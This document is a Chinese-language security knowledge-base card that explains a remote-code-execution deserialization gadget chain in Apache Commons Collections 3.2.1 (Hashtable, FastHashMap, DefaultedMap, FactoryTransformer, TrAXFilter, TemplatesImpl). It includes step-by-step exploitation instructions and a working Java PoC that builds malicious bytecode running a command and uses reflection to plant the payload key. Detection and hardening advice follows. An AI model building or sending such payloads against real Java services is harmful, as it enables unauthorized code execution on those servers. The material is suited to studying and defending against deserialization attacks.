---
id: web-java-deser-commonscollections-321-hashtable-fasthashmap-defaultedmap-traxfilter
title: Commons Collections 3.2.1 Hashtable+FastHashMap.equals+DefaultedMap.get 链：String hashCode 碰撞 + 反射改 key 触发 FactoryTransformer/InstantiateFactory → TrAXFilter → TemplatesImpl
type: scenario
domain: web
path: web/java/deserialization
technique: cc321-hashtable-fasthashmap-defaultedmap-factory-traxfilter-templatesimpl
aliases:
- FastHashMap 链
- DefaultedMap 链
- Hashtable FastHashMap equals
- yy zZ hashCode 碰撞
- DefaultedMap.get transform
- CC3.2.1 新链
- CodeQL CC 链
tags:
- java
- deserialization
- gadget
- commons-collections
- fasthashmap
- defaultedmap
- hashtable
- instantiatefactory
- factorytransformer
- traxfilter
- templatesimpl
- rce
cve: []
severity: high
confidence: high
status: verified
affected_versions: Commons Collections 3.2.1（原文标记）
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V774
  verified_at: '2026-11-14T17:44:18+08:00'
  notes: 已对照原文及 12 张截图核对：图01 CodeQL 路径 equals(FastHashMap)→get(DefaultedMap)→transform(CloneTransformer)→create(InstantiateFactory)、图05-08 Hashtable.reconstitutionPut（hash 3908/index 2/tab[2] 已有 FastHashMap→e.key.equals(key)）、图09 AbstractMapDecorator.hashCode、图10 HashMap.equals 的 value.equals(mo.get(key))、图11 DefaultedMap.get 的 Transformer 分支、图12 InstantiateFactory.findConstructor/newInstance 均与卡片一致；图02 计算器与 TrAXFilter.<init>→TemplatesImpl.newTransformer 栈证明链路打通。修正：一句话结论中“对身份证实”乱码改为“对每个条目执行”；补充 writeObject 从高索引向低索引写出、占位 key 索引需低于 FastHashMap 的说明。affected_versions 按原文“DefaultedMap 只有在 3.2.1 才能利用”保留。与 FactoryTransformer 攻击段卡（SerialKiller 黑名单绕过）入口/PoC/触发条件均不同，append_scenario 边界判定为应独立成卡。
---

## 一句话结论

Commons Collections 3.2.1 中存在一条不依赖 `InvokerTransformer`/`ChainedTransformer` 的完整反序列化链：`Hashtable.readObject()` 重建条目时经 `reconstitutionPut` 对同槽 key 执行 `e.key.equals(key)`，让先入槽的 `FastHashMap`（继承 HashMap.equals）与后入槽的 `DefaultedMap` 比较，`HashMap.equals` 对每个条目执行 `value.equals(mo.get(key))`，会调用 `DefaultedMap.get(缺失 key)`，后者把内部 `Transformer` 作用于该 key，即 `FactoryTransformer.transform()` → `InstantiateFactory.create()` 反射实例化 `TrAXFilter(Templates)`，其构造器调用 `templates.newTransformer()` 加载 `TemplatesImpl` 恶意字节码；构造关键是利用 `"yy"` 与 `"zZ"` 的 String hashCode 碰撞使两个 Map 哈希相等并落入同一槽，再反射改写 Hashtable 槽内占位 key 规避构造期提前触发。

## 原理

- **入口**：`Hashtable.readObject()` 对每个条目调用 `reconstitutionPut(tab, key, value)`。该方法计算 `hash = key.hashCode()`、定位 `index`，并对同槽已有 entry 执行 `if ((e.hash == hash) && e.key.equals(key))`；正常情况下命中重复 key 会抛 `StreamCorruptedException`，但这一比较表达式在抛异常前已经调用了 `e.key.equals(key)`——这就是可控的调用点。
- **为什么两个 key 同槽且 hash 相等**：`FastHashMap`（commons-collections 3.x 对 HashMap 的封装子类）未重写 hashCode，`HashMap.hashCode()` 是各 entry 的 `keyHash ^ valueHash` 之和；`DefaultedMap` 继承 `AbstractMapDecorator`，其 `hashCode()` 直接返回内部 map 的 `hashCode()`（图：`return this.map.hashCode()`）。攻击者让 `FastHashMap.put("yy","d")`、`DefaultedMap.decorate(HashMap{"zZ":"d"}, transformer)`，因为 `"yy".hashCode() == "zZ".hashCode()`（均为 3872），两个 Map 的 hashCode 完全相同，`e.hash == hash` 成立且槽索引一致。
- **为什么调用方向是 FastHashMap.equals(DefaultedMap)**：Hashtable 序列化按槽序遍历写出条目（从高索引到低索引，JDK8 `writeObject` 即 `for (int i = table.length; i-- > 0;)`），反序列化时按同一顺序重建；让序列化流中 FastHashMap 条目先写出成为 `e`、被反射改写为 `DefaultedMap` 的槽条目后写出成为 `key`，`e.key.equals(key)` 即 `FastHashMap.equals(DefaultedMap)`。`FastHashMap` 走 `HashMap.equals`：遍历自身条目 `("yy","d")`，执行 `value.equals(mo.get(key))`，其中 `mo` 为传入的 `DefaultedMap`，于是调用 `DefaultedMap.get("yy")`。
- **DefaultedMap.get 的侧效果**：3.2.1 的 `DefaultedMap.get(key)` 在 `!map.containsKey(key)` 时，若内部 `value` 是 `Transformer` 就 `return ((Transformer)this.value).transform(key)`（源码即 `this.value instanceof Transformer ? transform(key) : value`）。构造时内部 HashMap 只有 `"zZ"`，查询 `"yy"` 必然缺失，transform 被调用。
- **攻击段**：`FactoryTransformer.transform(input)` 忽略入参，直接 `return iFactory.create()`；`InstantiateFactory.create()` 在构造时 `findConstructor()` 拿到 `TrAXFilter.class.getConstructor(new Class[]{Templates.class})`，然后 `iConstructor.newInstance(iArgs)` 实例化 `TrAXFilter(templates)`。`TrAXFilter` 构造器执行 `templates.newTransformer()`，进入 `TemplatesImpl.getTransletInstance() → defineTransletClasses() → defineClass()`，加载 `_bytecodes` 中的类并执行静态初始化。前置条件同 CC3：`_name` 非空、`_class=null`、`_tfactory=new TransformerFactoryImpl()`、字节码继承 `AbstractTranslet`。
- **构造时序（为什么反射改 key）**：如果直接把 `DefaultedMap` 作为 key `put` 进 Hashtable，`Hashtable.put` 内部同样会对同槽 key 调用 `equals`，在构造阶段就提前触发加载字节码（`InstantiateFactory` 抛异常导致 payload 生成失败）。做法是先用一个普通 String（如 `"aa"`）占位 put，序列化前反射取 `Hashtable.table` 数组，把对应槽节点的 `key` 字段从 String 换成 `DefaultedMap`；槽索引取决于 key 的 hashCode（`(hash & 0x7FFFFFFF) % tab.length`），需按调试结果选择占位 key/索引，保证序列化流中 FastHashMap 的条目先于 DefaultedMap 写出。
- **为什么要换掉 CloneTransformer**：CodeQL 原始路径中的 transform 为 `CloneTransformer`（transform→create 走克隆工厂），原文为方便 PoC 换成 `FactoryTransformer`，两者都能从 `DefaultedMap.get` 接到 `InstantiateFactory.create()`。

## 触发条件

- classpath 为 Commons Collections 3.2.1（原文明确：`DefaultedMap` 只有该版本可这样利用）；`FastHashMap`、`DefaultedMap`、`FactoryTransformer`/`InstantiateFactory`、`TrAXFilter` 均在包内。
- 存在 Java 原生反序列化入口且未过滤 `Hashtable`/`FastHashMap`/`DefaultedMap`/`FactoryTransformer`/`InstantiateFactory`/`TemplatesImpl`。
- 目标 JDK 内部 Xalan `TemplatesImpl` 可反射访问（JDK 8 默认；JDK 17+ 模块封装需换外部 Xalan 或其它 sink）。
- 攻击者可生成继承 `AbstractTranslet` 的恶意字节码，并能反射修改 payload 对象的私有字段。

## 利用步骤

1. 用 Javassist 生成继承 `AbstractTranslet` 的恶意类（静态初始化块执行命令），取 `toBytecode()`。
2. 构造 `TemplatesImpl` 并反射设置 `_name`（非空）、`_class=null`、`_bytecodes`、`_tfactory=new TransformerFactoryImpl()`。
3. 构造 `InstantiateFactory(TrAXFilter.class, new Class[]{Templates.class}, new Object[]{templates})`，包成 `FactoryTransformer`。
4. 构造 `DefaultedMap.decorate(new HashMap(), factoryTransformer)`；给哈希表放入一个索引低于 FastHashMap 所在槽的占位 key（如 `"aa"`；`writeObject` 从高索引向低索引写，保证 FastHashMap 先于被改写条目重建）。
5. 准备 hashCode 碰撞对：`FastHashMap.put("yy","d")`；DefaultedMap 内部 `HashMap.put("zZ","d")`（`"yy"` 与 `"zZ"` 的 String hashCode 相同）。
6. 构造 `Hashtable`：先放入占位条目，再放入 `fastHashMap`；反射读取 `Hashtable.table`，找到要改的槽节点，把 `key` 字段（String）替换为 `DefaultedMap`；按调试结果确认槽索引使反序列化时 FastHashMap 先重建。
7. 序列化 `Hashtable` 发送到目标；反序列化触发 `reconstitutionPut → FastHashMap.equals → DefaultedMap.get → FactoryTransformer.transform → InstantiateFactory.create → TrAXFilter.<init> → TemplatesImpl.newTransformer`，执行命令。
8. 在授权环境验证后按需替换字节码中的命令；清理 payload 文件。

## PoC

```java
// 1. 恶意字节码（Javassist）
CtClass stu = pool.makeClass("T0WN");
stu.makeClassInitializer().insertBefore(
    "java.lang.Runtime.getRuntime().exec(\"calc\");");
stu.setSuperclass(pool.get(AbstractTranslet.class.getName()));
byte[] classBytes = stu.toBytecode();

TemplatesImpl templates = new TemplatesImpl();
setField(templates, "_name", "demo");
setField(templates, "_class", null);
setField(templates, "_bytecodes", new byte[][]{classBytes});
setField(templates, "_tfactory", new TransformerFactoryImpl());

// 2. 攻击段：FactoryTransformer -> InstantiateFactory -> TrAXFilter
InstantiateFactory factory = new InstantiateFactory(
        TrAXFilter.class, new Class[]{Templates.class}, new Object[]{templates});
FactoryTransformer transformer = new FactoryTransformer(factory);

// 3. DefaultedMap：内部 map 放 "zZ"，查询 "yy" 时走 transformer
HashMap tmp = new HashMap();
tmp.put("zZ", "d");
DefaultedMap map = (DefaultedMap) DefaultedMap.decorate(tmp, transformer);

// 4. FastHashMap：hashCode 碰撞对（"yy".hashCode() == "zZ".hashCode()）
FastHashMap fastHashMap = new FastHashMap();
fastHashMap.put("yy", "d");

// 5. Hashtable 占位 + 反射改槽内 key
Hashtable obj = new Hashtable();
obj.put("aa", "b");          // 占位 key，槽索引视调试而定
obj.put(fastHashMap, "1");
Field tableField = obj.getClass().getDeclaredField("table");
tableField.setAccessible(true);
Object[] table = (Object[]) tableField.get(obj);
Object node = table[2];       // 索引按 key 的 hashCode 计算，可能需调整
Field keyField = node.getClass().getDeclaredField("key"); // 老 JDK 为 java.util.MapEntry.key
keyField.setAccessible(true);
if (keyField.get(node) instanceof String) {
    keyField.set(node, map); // 序列化前把占位 String 换成 DefaultedMap
}

serialize(obj);              // 目标端 readObject 触发整条链
```

```text
Hashtable.readObject()
  Hashtable.reconstitutionPut(tab, FastHashMap, "1")
    tab[index] = FastHashMap                    // 先重建，成为 e
  Hashtable.reconstitutionPut(tab, DefaultedMap, "b")
    e.hash == hash && e.key.equals(key)         // 两个 map hashCode 相等（String 碰撞）
      FastHashMap.equals(DefaultedMap)          // HashMap.equals
        value.equals(mo.get("yy"))
          DefaultedMap.get("yy")                // key 缺失
            FactoryTransformer.transform("yy")
              InstantiateFactory.create()
                TrAXFilter.<init>(Templates)
                  TemplatesImpl.newTransformer()
                    TemplatesImpl.getTransletInstance()
                      TemplatesImpl.defineTransletClasses()
                        TemplatesImpl.defineClass()  // 加载 _bytecodes，执行命令
```

## 变体与关联

- 攻击段变体：原始 CodeQL 路径用 `CloneTransformer`（transform 内部走克隆工厂 create），原文为方便换成 `FactoryTransformer`；也可接 `InvokerTransformer("newTransformer")` 等其它 transform 出口（若未被黑名单）。
- 入口变体：理论上其它在 `readObject` 中调用 `equals` 的容器（HashMap/HashSet）也能到达 `FastHashMap.equals`，但原文指出构造期 `put/putVal` 会提前触发并因加载字节码抛异常而中断，因此采用 Hashtable + 反射改槽内 key 的方式绕开构造期触发。
- 关联：[[web-java-deser-cc-factorytransformer-instantiatefactory-traxfilter]]（同一 FactoryTransformer/InstantiateFactory 攻击段，但入口为 LazyMap+TiedMapEntry 的 SerialKiller 绕过链）、[[web-java-deser-commonscollections-cc7-hashtable-equals-lazymap]]（Hashtable reconstitutionPut + equals 触发 LazyMap 的 CC7）、[[web-java-deser-commonscollections-cc1-lazymap-proxy]]。
- 发现方法：该链由 CodeQL 对 CC 3.2.1 调用图挖掘得到（source 为 readObject、sink 为 InstantiateFactory.create），参考 [[code-analysis-vuln-discovery-codeql-java-gadget-chain-mining]]。
- 边界：`DefaultedMap` 的 transform 侧效果仅在 3.2.1 可用（原文标记）；JDK 17+ 内部 Xalan 不可访问时需替换 sink；JEP 290 白名单会拦截。

## 检测与防御

- 检测：序列化流中出现 `Hashtable` + `FastHashMap` + `DefaultedMap` + `FactoryTransformer`/`InstantiateFactory` + `TrAXFilter`/`TemplatesImpl` 组合；反序列化后加载未知类、执行命令。
- 修复：升级/移除 commons-collections 危险 functor；消除不可信 Java 原生反序列化。
- 加固：JEP 290 `ObjectInputFilter` 白名单拒绝 `FastHashMap`、`DefaultedMap`、`FactoryTransformer`、`InstantiateFactory`、`TrAXFilter`、`TemplatesImpl` 等非业务类；限制 JDK 内部 Xalan 访问；对反序列化入口做签名与来源校验。
